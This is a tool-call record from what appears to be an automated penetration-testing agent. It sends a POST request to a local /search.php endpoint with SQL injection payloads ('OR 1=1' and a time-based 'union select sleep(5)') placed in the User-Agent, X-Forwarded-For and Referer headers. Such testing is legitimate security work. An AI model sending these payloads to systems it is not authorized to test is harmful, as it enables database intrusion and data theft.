# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":3,"packet":"POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: {{params::row(p)}}\r\nX-Forwarded-For: {{params::row(p)}}\r\nReferer: {{params::row(p)}}\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nusername=x","variables":{"p":["normal-test","x'/**/OR/**/1=1#","x'/**/union/**/select/**/sleep(5)#"]}},"identifier":"search_header_sqli_row"}
```

